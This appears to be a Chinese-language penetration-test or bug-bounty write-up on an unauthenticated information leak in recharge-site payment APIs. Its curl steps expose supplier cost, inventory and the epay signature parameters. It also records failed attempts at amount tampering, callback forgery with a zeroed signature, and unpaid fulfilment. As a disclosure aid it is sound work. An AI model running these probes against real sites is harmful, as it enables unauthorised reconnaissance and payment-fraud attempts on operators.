# 代充站充值下单页 payment-options 未鉴权信息泄露（上游采购成本 / 库存 / 回调探测）

## 1. 适用面与指纹

- 自研代充 / 会员站，支付域统一前缀 `/api/recharge/public/*`。
- 商品以 `plan_code` 标识（如 `PLUS_MONTHLY`），响应为业务 JSON。
- 上游为易支付（epay）系网关，建单接口为 `POST /api/recharge/public/payments`。
- 指纹响应结构：`{"success":true,"product":{...},"inventory_available":N,"online_payment_available":true,"checks":{"inventory":{...},"callback":{...}},"providers":[...]}`。

## 2. 前置条件

- 公网可达即可，**无需账号 / Cookie / Authorization / Token**。
- 必须 `curl --noproxy '*'` 直连（本类目标走本机或平台 mitm 代理会改写响应、造成假阴性）。
- 只读 GET，串行间隔 ≥2s，不做写入型操作。

## 3. 复现步骤

### 3.1 主判据：匿名读取定价 + 上游成本 + 库存 + 回调探测

```bash
H='https://<HOST>'
PC='<PLAN_CODE>'
curl -sS --noproxy '*' -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)' \
     -H 'Accept: application/json' \
     "$H/api/recharge/public/payment-options?plan_code=$PC" \
     -w '\n[%{http_code} %{size_download}B]\n'
```

期望响应（字段名为实测契约，值随站点变化）：

```json
{
  "success": true,
  "product": {"code": "<PLAN_CODE>", "name": "<商品名>", "amount": 150, "currency": "CNY"},
  "inventory_available": 2,
  "online_payment_available": true,
  "checks": {
    "inventory": {
      "active_pool_count": 4,
      "mismatched_pool_count": 0,
      "available_count": 2,
      "maximum_supplier_cost_cents": 10800
    },
    "callback": {"checkedAt": 1794422266514, "reachable": true, "message": "公网回调入口可访问"}
  },
  "providers": [
    {"id": 1, "code": "epay", "name": "易支付", "provider_type": "epay",
     "methods": ["alipay", "wechat"], "configured": true}
  ]
}
```

判定：HTTP 200 + `application/json`，且同时出现
`product.amount`（零售价）、`checks.inventory.maximum_supplier_cost_cents`（单件采购成本上限）、
`active_pool_count` / `available_count`（实时库存）、`checks.callback.reachable`（服务端回调连通性探测结果）。

### 3.2 证明与登录态无关（排除单账号配置问题）

用同站自注册的普通会员会话（`POST /account/register` 等公开注册入口取得 Cookie）复打同一 URL：

- 若 `checks` 与 `providers` 字段集合和值完全一致（尤其 `maximum_supplier_cost_cents` 不变）→
  属接口设计层对外暴露，不是某个账号的权限配置错误。
- 若带 Cookie 后字段消失或报 401/403，则本条不成立（该实现按登录态收敛了字段）。

### 3.3 补充面：建单响应回显上游网关完整签名参数

带一个有效会员会话建单（金额字段仅用于观察是否被采信）：

```bash
curl -sS --noproxy '*' -X POST "$H/api/recharge/public/payments" \
  -H 'Content-Type: application/json' \
  -H 'Cookie: <MEMBER_SESSION>' \
  -d '{"plan_code":"<PLAN_CODE>","provider_code":"epay","payment_method":"alipay",
       "request_id":"<UUID>","amount":1,"price":1,"total_amount":1,
       "amount_cents":1,"money":1,"total_fee":1,"pay_amount":1}'
```

期望 201，`payment.checkout_url` 形如：

```
https://<UPSTREAM_GATEWAY>/xpay/epay/submit.php?pid=<PID>&type=alipay
  &out_trade_no=<PAYMENT_NO>
  &notify_url=https%3A%2F%2F<HOST>%2Fapi%2Frecharge%2Fpublic%2Fpayment%2Fcallback%2Fepay
  &return_url=...
  &name=...
  &money=<服务端按 plan_code 定价>
  &sign_type=MD5
  &sign=<32位hex>
```

判据：`pid`、`notify_url`、`sign_type=MD5`、真实 `sign` 全部明文回显；
同时注入的 `amount/price/money/total_amount/amount_cents/total_fee/pay_amount` 全部被忽略，
`checkout_url` 内的 `money` 与 `sign` 也按服务端定价生成 → **金额不可控**。

## 4. 支付链安全边界（同轮必做的四项负结论，勿据此宣称可上分）

1. **金额篡改**：注入上述 8 个金额字段全部无效，订单金额与签名金额仍由 `plan_code` 决定。
2. **回调伪造**：`POST /api/recharge/public/payment/callback/epay`
   带 `pid` + `trade_no` + `out_trade_no` + `money` + `trade_status=TRADE_SUCCESS` + `sign=全0` → `400 "fail"`；
   去掉 `sign/sign_type`、空 body 同样 `400 "fail"` → 验签在位。
3. **未支付履约**：`POST /api/recharge/public/payments/{payment_no}/fulfill` →
   `409 {"success":false,"error":"payment_not_paid","message":"付款结果尚未确认"}`。
4. **跨账号读单**：B 会话读 A 的 `payment_no` → `404 payment_not_found`；匿名 → `401 login_required`；
   B 的 `/account/payment-orders` 为空数组 → 归属校验正常。

结论：本条可成立的是「信息暴露」，不是「资金可篡改」。如后续要升级定级，需另找到金额采信或验签缺失的独立证据。

## 5. 影响与定级

- `maximum_supplier_cost_cents`（10800 分）对比 `product.amount`（150 元）→ 直接暴露单件采购成本与毛利结构。
- `active_pool_count` / `available_count` → 实时库存规模与补货节奏，可供竞品或验证者判断供给能力。
- `checks.callback.reachable` → 证明服务端会对外主动发起回调连通性探测，为回调伪造 / 服务端出网探测侦查提供现成信号；
  注意 `reachable=true/false` 本身不是漏洞判据。
- 建单单响应回显上游 `pid/notify_url/sign_type/sign` → 精确暴露回调地址与签名算法，为定向撞商户密钥 / 伪造回调提供打击面（本轮伪造未成功）。
- 未取得身份、未篡改金额、未产生资金影响 → **medium**。

## 6. 失败时的常见原因

- `404` / SPA 兜底：`plan_code` 不存在或前缀不是 `/api/recharge/public/*`；从前端 bundle / 商品页提取真实 plan_code 再试。
- `401` / `403`：该构建可能把接口收敛到登录态；先自注册普通账号带 Cookie 复测，并做匿名/登录双态对照。
- `200` 但没有 `checks`：该实例为旧构建或未启用库存/回调模块，不能据此否定其他实例。
- `000` / TLS EOF / 返回网关页：走了本机或平台代理；加 `--noproxy '*'`（或 requests `trust_env=False`）重打。
- `callback.reachable=false`：可能是目标出网受限，属环境差异，不构成漏洞不成立的证据。
- 建单 201 但 `checkout_url` 无 `sign`：上游为非 epay 通道（如 stripe/creem），字段契约不同，按实际响应记录。